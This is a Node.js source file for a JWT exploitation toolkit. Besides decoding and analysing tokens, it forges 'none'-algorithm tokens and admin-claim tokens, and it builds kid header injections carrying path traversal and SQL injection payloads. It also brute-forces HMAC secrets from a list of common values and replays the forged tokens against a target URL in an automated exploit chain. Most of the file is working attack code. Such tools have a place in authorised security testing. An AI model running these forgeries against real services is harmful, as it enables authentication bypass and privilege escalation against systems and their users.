#!/usr/bin/env node
/**
 * JWT TOOLKIT PRO — JWT Analysis, Manipulation & Exploitation
 * - JWT decoding & analysis
 * - Algorithm confusion (none, HMAC->RSA)
 * - Key confusion (JWK injection, kid traversal)
 * - Weak HMAC secret brute-force
 * - Token manipulation & replay
 */
const crypto = require('crypto');
const axios = require('axios');

class JWTToolkit {
  constructor(config = {}) {
    this.timeout = config.timeout || 15000;
    this.logger = config.logger || console;
    this.commonSecrets = [
      'secret', 'password', 'changeme', 'admin', 'key', 'private',
      '123456', '12345678', '123456789', 'qwerty', 'letmein',
      'jwt_secret', 'jwt_secret_key', 'secret_key', 'api_secret',
      'secretkey', 'mysecret', 'supersecret', 'password123',
      'test', 'testing', 'dev', 'development', 'production',
      'access_token_secret', 'refresh_token_secret', 'token_secret',
      'hmac_secret', 'rsa_key', '[hardcoded]', 'default_secret',
    ];
  }

  decode(token) {
    try {
      const parts = token.split('.');
      if (parts.length !== 3) return { error: 'Invalid JWT format', valid: false };

      const header = JSON.parse(Buffer.from(parts[0], 'base64url').toString('utf8'));
      const payload = JSON.parse(Buffer.from(parts[1], 'base64url').toString('utf8'));
      const signature = parts[2];

      return {
        valid: true,
        header,
        payload,
        signature,
        algorithm: header.alg || 'none',
        type: header.typ || 'JWT',
        keyId: header.kid || null,
        jwk: header.jwk || null,
        jku: header.jku || null,
        expiresAt: payload.exp ? new Date(payload.exp * 1000).toISOString() : null,
        issuedAt: payload.iat ? new Date(payload.iat * 1000).toISOString() : null,
        notBefore: payload.nbf ? new Date(payload.nbf * 1000).toISOString() : null,
        isExpired: payload.exp ? (Date.now() / 1000) > payload.exp : false,
        isEmptySecret: token.endsWith('.'),
      };
    } catch (e) {
      return { error: e.message, valid: false };
    }
  }

  analyze(token) {
    const decoded = this.decode(token);
    if (!decoded.valid) return decoded;

    const issues = [];

    // Check algorithm
    if (decoded.algorithm === 'none' || decoded.algorithm === 'None') {
      issues.push({ severity: 'critical', type: 'alg_none', detail: 'Algorithm is "none" — signature validation bypass' });
    }
    if (decoded.algorithm === 'HS256' || decoded.algorithm === 'HS384' || decoded.algorithm === 'HS512') {
      issues.push({ severity: 'high', type: 'hmac', detail: 'HMAC algorithm — symmetric key could be brute-forced' });
    }
    if (decoded.algorithm.startsWith('RS') || decoded.algorithm.startsWith('PS') || decoded.algorithm === 'ES256' || decoded.algorithm === 'ES384' || decoded.algorithm === 'ES512') {
      issues.push({ severity: 'info', type: 'asymmetric', detail: 'Asymmetric algorithm — check for algorithm confusion to HMAC' });
    }

    // kid injection potential
    if (decoded.keyId) {
      issues.push({ severity: 'medium', type: 'kid_injection', detail: 'kid parameter present — test for path traversal / SQL injection in kid' });
    }

    // jku header
    if (decoded.jku) {
      issues.push({ severity: 'high', type: 'jku', detail: 'jku header present — test for JWK Set URL spoofing' });
    }

    // jwk header
    if (decoded.jwk) {
      issues.push({ severity: 'high', type: 'jwk_injection', detail: 'jwk header present — test for embedded JWK attack' });
    }

    // Empty signature
    if (decoded.isEmptySecret) {
      issues.push({ severity: 'critical', type: 'empty_signature', detail: 'Empty signature — no secret configured' });
    }

    // Expired
    if (decoded.isExpired) {
      issues.push({ severity: 'low', type: 'expired', detail: 'Token is expired' });
    }

    // Missing expiry
    if (!decoded.payload.exp) {
      issues.push({ severity: 'medium', type: 'no_expiry', detail: 'Token has no expiration — infinite validity' });
    }

    // Weak claims
    if (decoded.payload.role === 'admin' || decoded.payload.role === 'administrator') {
      issues.push({ severity: 'info', type: 'role_in_token', detail: 'Role stored in token — check for privilege escalation' });
    }
    if (decoded.payload.isAdmin === true || decoded.payload.is_admin === true || decoded.payload.admin === true) {
      issues.push({ severity: 'info', type: 'admin_flag', detail: 'Admin flag in token — check for privilege escalation via flag manipulation' });
    }

    return { decoded, issues, token };
  }

  forgeNone(token) {
    const decoded = this.decode(token);
    if (!decoded.valid) return { error: 'Invalid token' };

    const modHeader = Buffer.from(JSON.stringify({ ...decoded.header, alg: 'none' })).toString('base64url');
    const modPayload = Buffer.from(JSON.stringify(decoded.payload)).toString('base64url');
    const noneToken = `${modHeader}.${modPayload}.`;

    return {
      original: token,
      forged: noneToken,
      instructions: 'Submit with algorithm=none. Server may skip signature verification.'
    };
  }

  forgeKidInjection(token, kidPayload) {
    const decoded = this.decode(token);
    if (!decoded.valid) return { error: 'Invalid token' };

    const modHeader = { ...decoded.header, kid: kidPayload || '../../../../../dev/null' };
    const headerB64 = Buffer.from(JSON.stringify(modHeader)).toString('base64url');
    const payloadB64 = Buffer.from(JSON.stringify(decoded.payload)).toString('base64url');

    return {
      original: token,
      header: modHeader,
      forged: `${headerB64}.${payloadB64}.${decoded.signature}`,
      kidPayload: modHeader.kid,
    };
  }

  forgeAdminClaim(token) {
    const decoded = this.decode(token);
    if (!decoded.valid) return { error: 'Invalid token' };

    const modPayload = {
      ...decoded.payload,
      role: decoded.payload.role || 'admin',
      admin: true,
      isAdmin: true,
      is_admin: true,
      privileges: 'all',
      scope: '*'
    };

    const headerB64 = Buffer.from(JSON.stringify(decoded.header)).toString('base64url');
    const payloadB64 = Buffer.from(JSON.stringify(modPayload)).toString('base64url');

    return {
      original: token,
      payload: modPayload,
      forged: `${headerB64}.${payloadB64}.${decoded.signature}`,
      instructions: 'Submit modified token — server may have improper signature validation'
    };
  }

  async bruteHS256(token) {
    const decoded = this.decode(token);
    if (!decoded.valid) return { error: 'Invalid token' };
    if (!['HS256', 'HS384', 'HS512'].includes(decoded.algorithm)) {
      return { error: 'Not an HMAC algorithm: ' + decoded.algorithm };
    }

    const parts = token.split('.');
    const msg = `${parts[0]}.${parts[1]}`;
    const signature = Buffer.from(parts[2], 'base64url');

    const hashAlg = { HS256: 'sha256', HS384: 'sha384', HS512: 'sha512' }[decoded.algorithm];

    const results = [];
    for (const secret of this.commonSecrets.slice(0, 30)) {
      const hmac = crypto.createHmac(hashAlg, secret);
      hmac.update(msg);
      const computed = hmac.digest();
      if (computed.equals(signature)) {
        results.push({ secret, algorithm: decoded.algorithm, verified: true });
        if (results.length >= 3) break;
      }
    }

    return {
      token,
      algorithm: decoded.algorithm,
      tested: Math.min(this.commonSecrets.length, 30),
      found: results.length,
      secrets: results,
    };
  }

  async replayTest(token, targetUrl, endpoint = '/') {
    try {
      const resp = await axios.get(targetUrl + endpoint, {
        timeout: this.timeout,
        headers: { 'Authorization': `Bearer ${token}` },
        validateStatus: () => true,
      });
      return { status: resp.status, length: JSON.stringify(resp.data || '').length, headers: resp.headers };
    } catch (e) {
      return { error: e.message };
    }
  }

  async fullExploitChain(token, targetUrl) {
    const analysis = this.analyze(token);
    const exploits = [];

    // Try none algorithm
    const noneToken = this.forgeNone(token);
    if (noneToken.forged) exploits.push({ name: 'none_algorithm', ...noneToken });

    // Try admin claim manipulation
    const adminToken = this.forgeAdminClaim(token);
    if (adminToken.forged) exploits.push({ name: 'claim_manipulation', ...adminToken });

    // Try kid injection
    const kidTokens = [
      this.forgeKidInjection(token, '../../../../../dev/null'),
      this.forgeKidInjection(token, '../../../../../etc/passwd'),
      this.forgeKidInjection(token, '1\' UNION SELECT 1--'),
    ];
    exploits.push(...kidTokens.filter(k => k.forged).map(k => ({ name: 'kid_injection', ...k })));

    // Test bruted tokens against endpoint
    if (targetUrl) {
      const testTokens = [noneToken.forged, adminToken.forged, ...kidTokens.filter(k => k.forged).map(k => k.forged)];
      for (const testToken of testTokens) {
        if (!testToken) continue;
        const result = await this.replayTest(testToken, targetUrl);
        exploits.push({ name: 'replay', token: testToken, result });
      }
    }

    return {
      analysis: analysis.issues,
      decoded: analysis.decoded,
      exploits,
      summary: {
        total_issues: analysis.issues.length,
        critical: analysis.issues.filter(i => i.severity === 'critical').length,
        exploits_generated: exploits.length,
      }
    };
  }
}

module.exports = JWTToolkit;
